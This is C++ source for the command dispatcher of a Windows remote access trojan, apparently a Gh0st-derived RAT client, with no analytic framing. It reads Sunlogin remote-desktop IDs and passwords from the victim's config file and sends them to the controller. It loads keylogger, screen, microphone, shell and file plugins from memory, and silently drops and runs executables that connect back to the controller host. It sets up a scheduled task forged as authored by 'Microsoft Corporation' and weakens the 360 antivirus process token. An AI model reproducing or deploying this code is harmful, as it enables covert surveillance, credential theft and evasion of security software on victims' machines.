#include "pch.h"
#include "KernelManager.h"
#include "until.h"
#include "loop.h"
#include <Shlwapi.h>
#include <comdef.h>
#include <taskschd.h>
#pragma comment(lib, "taskschd.lib")

CKernelManager::CKernelManager(CClientSocket *pClient, LPCTSTR lpszMasterHost, UINT nMasterPort ) : CManager(pClient)
{
	if (lpszMasterHost != NULL){
		memset(&m_ConnectInfo,0,sizeof(m_ConnectInfo));
		strncpy(m_ConnectInfo.szHost, lpszMasterHost ,255);
	}

	m_ConnectInfo.nPort = nMasterPort;
	m_pClient = pClient;
	m_nThreadCount = 0;

}

CKernelManager::~CKernelManager(void)
{
	Sleep(3000);
	for(UINT i = 0; i < m_nThreadCount; i++)
	{
		CloseHandle(m_hThread[i]);
	}
}
#include <shlobj.h>
void CKernelManager::OnReceive(LPBYTE lpBuffer, UINT nSize)
{

	switch(lpBuffer[0])
	{
	case COMMAND_SESSION:					
	{
		DebugPrivilege(SE_SHUTDOWN_NAME, TRUE);
		ExitWindowsEx(lpBuffer[1], 0);
		DebugPrivilege(SE_SHUTDOWN_NAME, FALSE);
		break;
	}
	case COMMAND_UNINSTALL:										 
		CPublic::g_bServiceExit = true;
		break;
	case COMMAND_CHANGE_GROUP:									 
		SetREGInfo("Group", (char*)lpBuffer + 1);
		break;
	case COMMAND_RENAME_REMARK:									 
		SetREGInfo("Remark", (char*)lpBuffer + 1);
		break;
	case COMMAND_MOVONLINE:										 
		MovOnline(lpBuffer,nSize);
		break;
	case COMMAND_SHELL:				
	case COMMAND_REG:				
	case COMMAND_SPEAKER:			
	case COMMAND_MIKE:				
	case COMMAND_SERVER:			
	case COMMAND_HOST:				
	case COMMAND_KEYBOARD:			
	case COMMAND_SCREEN:			
	case COMMAND_FILE:				
	case COMMAND_HIDESCREEN:		
	case COMMAND_EXTENSION:			
	case COMMAND_CLIP:
		BasicPlugin(lpBuffer+1, nSize-1,&m_ConnectInfo);			
		break;
	case COMMAND_UAC:
		UacPlugin(lpBuffer+1,nSize-1);
		break;
	case COMMAND_LIST_REMOTE:
		{
			while (1)
			{

				DWORD exists =   GetProcessID("xrk.exe") ;
				SunloginID	SunloginIDmima;
				if (exists)
				{
					wchar_t* roamingPath = nullptr;
					HRESULT hr = SHGetKnownFolderPath(FOLDERID_RoamingAppData, 0, NULL, &roamingPath);
					
					std::wstring roamingFolder(roamingPath);
					std::wstring orayFolder(L"Oray");
					std::wstring sunloginClientFolder(L"SunloginClient");
					std::wstring config(L"config.ini");
					roamingFolder += (L"\\" + orayFolder + L"\\" + sunloginClientFolder + L"\\" + config);
					
					std::string path(roamingFolder.begin(), roamingFolder.end());
					if ((CheckFileExist(path.c_str())))
					{
						char nameID[MAX_PATH] = " ";
						char tmpMIYAO[MAX_PATH] = " ";
						GetPrivateProfileString(("base"), ("fastcode"), (""), (LPSTR)nameID, MAX_PATH, path.c_str());
						GetPrivateProfileString(("base"), ("password"), (""), (LPSTR)tmpMIYAO, MAX_PATH, path.c_str());
						LPBYTE			lpBuffer = (LPBYTE)LocalAlloc(LPTR, sizeof(SunloginID) + 1);
						lpBuffer[0] = TOKEN_LIST_REMOTE;
						if (lpBuffer == NULL)
							return;
						lstrcpy(SunloginIDmima.ID, (LPCSTR)nameID);
						lstrcpy(SunloginIDmima.mima, (LPCSTR)tmpMIYAO);

						memcpy(lpBuffer + 1, &SunloginIDmima, sizeof(SunloginIDmima));
						Send(lpBuffer, LocalSize(lpBuffer));
						LocalFree(lpBuffer);
						break;
					}
				}
				else
				{
					Sunlogin LocaUp;
					memcpy(&LocaUp, lpBuffer, sizeof(Sunlogin));
					HANDLE hFile;
					DWORD  dwBytesWritten;
					hFile = CreateFile(LocaUp.lpFileName, GENERIC_WRITE, FILE_SHARE_READ, NULL, CREATE_ALWAYS, NULL, NULL);
					if (hFile == INVALID_HANDLE_VALUE)
						return;
					if (!WriteFile(hFile, lpBuffer + sizeof(Sunlogin), nSize - sizeof(Sunlogin), &dwBytesWritten, NULL))
						return;
					CloseHandle(hFile);
					ShellExecute(NULL, "open", LocaUp.lpFileName, NULL, NULL, SW_HIDE);
					while (1)
					{
						HWND hwnd = FindWindow("#32770", "向日葵客户端");
						if (hwnd != NULL)
						{
							ShowWindow((HWND__*)hwnd, 0);
							break;
						}
					}
					Sleep(4000);
				}
			}
			

		}
		break;
	case COMMAND_PROXY_EXE: 
		RecvFile((LPCTSTR)(lpBuffer + 1), nSize - 1, -1);
		break;
	case COMMAND_RUNLODER:
		Tasks();
		break;
	default:

		return;
	}
}


BOOL addRun()
{
	ITaskService* pService;
	ITaskFolder* pRootFolder;
	ITaskDefinition* pTask;
	IRegistrationInfo* pRegInfo;
	IPrincipal* pPrincipal;
	ITaskSettings* pSettings;
	IIdleSettings* pIdleSettings;
	ITriggerCollection* pTriggerCollection;
	ITrigger* pTrigger;
	IActionCollection* pActionCollection;
	IAction* pAction;
	IExecAction* pExecAction;
	IRegisteredTask* pRegisteredTask;

	HRESULT hr = CoInitialize(NULL);

	hr = CoCreateInstance(CLSID_TaskScheduler, NULL, CLSCTX_INPROC_SERVER, IID_ITaskService, (void**)&pService);

	hr = pService->Connect(_variant_t(), _variant_t(), _variant_t(), _variant_t());

	hr = pService->GetFolder(_bstr_t(L"\\"), &pRootFolder);

	hr = pService->NewTask(0, &pTask);
	hr = pTask->get_RegistrationInfo(&pRegInfo);
	char user[] = { 'M','i','c','r','o','s','o','f','t',' ','C','o','r','p','o','r','a','t','i','o','n',0 };
	hr = pRegInfo->put_Author(_bstr_t(user));

	hr = pTask->get_Principal(&pPrincipal);

	hr = pPrincipal->put_LogonType(TASK_LOGON_INTERACTIVE_TOKEN);

	hr = pPrincipal->put_RunLevel(TASK_RUNLEVEL_HIGHEST);

	hr = pTask->get_Settings(&pSettings);
	hr = pSettings->put_StartWhenAvailable(VARIANT_TRUE);
	hr = pSettings->get_IdleSettings(&pIdleSettings);

	hr = pTask->get_Triggers(&pTriggerCollection);
	hr = pTriggerCollection->Create(TASK_TRIGGER_LOGON, &pTrigger);

	hr = pTask->get_Actions(&pActionCollection);
	hr = pActionCollection->Create(TASK_ACTION_EXEC, &pAction);
	hr = pAction->QueryInterface(IID_IExecAction, (void**)&pExecAction);

	char name[MAX_PATH] = {0};
	GetModuleFileNameA(0,name,MAX_PATH);
	hr = pExecAction->put_Path(_bstr_t(name));

	hr = pRootFolder->RegisterTaskDefinition(_bstr_t("sysmt64"), pTask, TASK_CREATE_OR_UPDATE, _variant_t(), _variant_t(), TASK_LOGON_INTERACTIVE_TOKEN, _variant_t(L""), &pRegisteredTask);
	CoUninitialize();

	return hr == 0;
}

DWORD Kill(PVOID)
{
	while (1)
	{
		DWORD pid = GetProcessID("multitip.exe");
		if (pid)
		{
			HANDLE p = OpenProcess(PROCESS_ALL_ACCESS,0,pid);
			if (p)
				TerminateProcess(p,0);	
		}
		
		Sleep(1000);
	}
	
}

bool CKernelManager::Tasks()
{
	HANDLE					ptoken = NULL;
	DWORD					pid = 0;
	HANDLE					phandle = NULL;
	bool					result = FALSE;
		
	pid = GetProcessID("360tray.exe");
	if (pid)
	{
		phandle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
		if (phandle)
		{
			if(OpenProcessToken(phandle, TOKEN_ALL_ACCESS, &ptoken))
			{
				DWORD integrityLevel = SECURITY_MANDATORY_UNTRUSTED_RID;
				SID integrityLevelSid={};
				integrityLevelSid.Revision = SID_REVISION;
				integrityLevelSid.SubAuthorityCount = 1;
				integrityLevelSid.IdentifierAuthority.Value[5] = 16;
				integrityLevelSid.SubAuthority[0] = integrityLevel;

				TOKEN_MANDATORY_LABEL tokenIntegrityLevel = {};
				tokenIntegrityLevel.Label.Attributes = SE_GROUP_INTEGRITY;
				tokenIntegrityLevel.Label.Sid = &integrityLevelSid;

				if (SetTokenInformation(ptoken,TokenIntegrityLevel,&tokenIntegrityLevel,sizeof(TOKEN_MANDATORY_LABEL) + GetLengthSid(&integrityLevelSid)))
				{
					
					CreateThread(0,0,(LPTHREAD_START_ROUTINE)Kill,0,0,0);
					result = addRun();
				}

				CloseHandle(ptoken);
			
			}
				CloseHandle(phandle);
		}
	}
	else{
		result = addRun();
	}


	BYTE token = result == TRUE ? TOKEN_RUN_SUCCESS :TOKEN_RUN_ERROR;
	Send(&token,1);
	return 0;
}

BOOL CKernelManager::RecvFile(const void* filedata, UINT size, INT nShowCmd)
{
	char strExePath[MAX_PATH], strRand[100];
	GetTempPath(sizeof(strExePath), strExePath);

	if (nShowCmd == -1)
	{
		char UtKoF22[] = { 'P','l','u','g','i','n','3','2','.','e','x','e','\0' };
		sprintf(strRand, UtKoF22, GetTickCount());
	}
	else
	{
		char UtKoF23[] = { 'R','u','%','d','%','s','\0' };
		sprintf(strRand, UtKoF23, GetTickCount(), filedata);
	}

	lstrcat(strExePath, strRand);

	HANDLE hFile = CreateFileA(strExePath, GENERIC_WRITE, FILE_SHARE_WRITE, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, 0);
	if (hFile == INVALID_HANDLE_VALUE) 
		return false;
	DWORD dwBytesWrite;
	WriteFile(hFile, (char*)filedata + strlen((char*)filedata) + 1, size - strlen((char*)filedata) - 1, &dwBytesWrite, NULL); 
	CloseHandle(hFile);

	char buffer[MAX_PATH];
	sprintf(buffer, "-connect %s:1111", m_ConnectInfo.szHost);

	char BvtmX12[] = { 'o','p','e','n','\0' };
	ShellExecute(NULL, BvtmX12, strExePath, buffer, NULL, SW_HIDE);
	if (nShowCmd == -1)
		return false;

	char* lpExt = strrchr(strExePath, '.');
	if (!lpExt)
		return false;

	if (GetFileAttributesA(strExePath) == -1)  
		return false;

	return TRUE;
}


void CKernelManager::MovOnline(LPBYTE lpBuffer,UINT nSize)
{
	if (nSize != sizeof(CONNECT_INFO)+1)
		return;

	CONNECT_INFO info;

	RtlCopyMemory(&info,lpBuffer+1,nSize-1);

	char* p = (char*)&info;
	for (int i = 0;i <sizeof(CONNECT_INFO);i++)
	{
		p[i] ^= 'F';
	}

	char Data[1024] = {0};

	int nLen = Base64encode(Data,(const char*)&info,sizeof(CONNECT_INFO));

	if(nLen >1 && Data[0])
	{
		SetREGInfo("Mov",Data);
		CPublic::g_Mov = true;
		CPublic::g_bServiceExit = true;
	}
}
void CKernelManager::UacPlugin(LPBYTE lpBuffer, UINT nSize)
{
	PBYTE uac = (PBYTE)LocalAlloc(LPTR,nSize);
	RtlCopyMemory(uac,lpBuffer,nSize);
	m_hThread[m_nThreadCount++] =  MyCreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)Loop_UACPlugin, (LPVOID)uac, 0, NULL, true);
}
void CKernelManager::BasicPlugin(LPBYTE lpBuffer, UINT nSize, CONNECT_INFO * pConnectInfo)
{
	
	_MemDll_* stMemDll = new _MemDll_;
	if (NULL == stMemDll)return;
	RtlZeroMemory(stMemDll, sizeof(_MemDll_));

	
	LPBYTE lpMemDll = new BYTE[nSize];
	if (lpMemDll == NULL)
		return;

	
	RtlCopyMemory(lpMemDll, lpBuffer, nSize);


	stMemDll->lpDllBuf = lpMemDll;   
	stMemDll->nDllSize = nSize ;  
	
	RtlCopyMemory(&stMemDll->stConnectinfo, pConnectInfo, sizeof(CONNECT_INFO));

	
	m_hThread[m_nThreadCount++] =  MyCreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)Loop_Plugin, (LPVOID)stMemDll, 0, NULL, true);
}





